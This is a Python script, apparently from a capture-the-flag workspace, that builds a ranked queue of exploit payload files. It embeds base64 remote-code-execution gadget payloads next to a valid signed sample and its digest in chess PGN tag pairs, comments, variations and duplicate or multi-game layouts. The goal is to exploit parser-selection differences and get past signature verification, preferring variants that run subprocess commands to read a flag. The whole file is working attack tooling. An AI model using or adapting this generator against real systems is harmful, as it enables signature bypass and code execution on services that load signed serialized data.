#!/usr/bin/env python3
"""Build a compact queue for chess PGN/tag-pair inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-pgn-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def esc(value: bytes) -> str:
    return value.decode("ascii").replace("\\", "\\\\").replace('"', '\\"')


def tag(name: str, value: bytes | str) -> str:
    raw = value if isinstance(value, bytes) else value.encode("ascii")
    return f'[{name} "{esc(raw)}"]'


def comment(fields: list[tuple[str, bytes]]) -> str:
    return "{" + " ".join(f"{name}={esc(value)}" for name, value in fields) + "}"


def game(tags: list[str], movetext: str = "1. e4 e5 2. Nf3 Nc6 1/2-1/2", active: str = "next") -> bytes:
    defaults = [
        tag("Event", "cucumber-farm"),
        tag("Site", "chal3"),
        tag("Round", "1"),
        tag("White", "current"),
        tag("Black", "next"),
        tag("Result", "1/2-1/2"),
        tag("Active", active),
    ]
    return ("\n".join(defaults + tags) + "\n\n" + movetext + "\n").encode("ascii")


def multi_game(parts: list[bytes]) -> bytes:
    return b"\n".join(parts)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "variation" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if value_mode in {"tags", "comments"}:
        value += 12
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_mode:{rec.get('value_mode')}",
        f"pgn_shape:{rec.get('pgn_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    for fieldset, payload_key, digest_key in fieldsets:
        valid_tags = [tag(payload_key, valid_b64), tag(digest_key, valid_digest)]
        rce_tags = [tag(payload_key, rce_b64), tag(digest_key, valid_digest)]
        valid_fields = [(payload_key.lower(), valid_b64), (digest_key.lower(), valid_digest)]
        rce_fields = [(payload_key.lower(), rce_b64), (digest_key.lower(), valid_digest)]
        rows.extend(
            [
                ("pgn_duplicate_tags_valid_then_rce", fieldset, "tags", "duplicate_tags", game([*valid_tags, *rce_tags])),
                ("pgn_duplicate_tags_rce_then_valid", fieldset, "tags", "duplicate_tags", game([*rce_tags, *valid_tags], active="current")),
                ("pgn_games_valid_then_rce", fieldset, "tags", "multi_game", multi_game([game(valid_tags, active="current"), game(rce_tags)])),
                ("pgn_games_rce_then_valid", fieldset, "tags", "multi_game", multi_game([game(rce_tags), game(valid_tags, active="current")])),
                (
                    "pgn_comments_valid_then_rce",
                    fieldset,
                    "comments",
                    "comments",
                    game([], f"1. e4 {comment(valid_fields)} e5 2. Nf3 {comment(rce_fields)} Nc6 1/2-1/2"),
                ),
                (
                    "pgn_variation_rce",
                    fieldset,
                    "variation",
                    "variation",
                    game(valid_tags, f"1. e4 e5 (1... c5 {comment(rce_fields)}) 2. Nf3 Nc6 1/2-1/2"),
                ),
            ]
        )

    rows.extend(
        [
            ("pgn_full_inner_duplicate_tags", "inner", "tags", "duplicate_tags", game([tag("Inner", valid_inner), tag("Inner", rce_inner)])),
            ("pgn_full_inner_games", "inner", "tags", "multi_game", multi_game([game([tag("Inner", valid_inner)], active="current"), game([tag("Inner", rce_inner)])])),
            ("pgn_full_inner_comments", "inner", "comments", "comments", game([], f"1. e4 {comment([('inner', valid_inner)])} e5 2. Nf3 {comment([('inner', rce_inner)])} Nc6 1/2-1/2")),
            ("pgn_full_inner_variation", "inner", "variation", "variation", game([tag("Inner", valid_inner)], f"1. e4 e5 (1... c5 {comment([('inner', rce_inner)])}) 2. Nf3 Nc6 1/2-1/2")),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_mode, pgn_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_pgn_{pattern_name}_{fieldset}_{value_mode}_{pgn_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_pgn",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_mode": value_mode,
                    "pgn_shape": pgn_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in PGN tag-pairs/comments/variations to target parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_pgn_rank"] = idx
        rec["inner_pgn_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "value_modes": {}, "pgn_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("pgn_shapes", str(rec.get("pgn_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
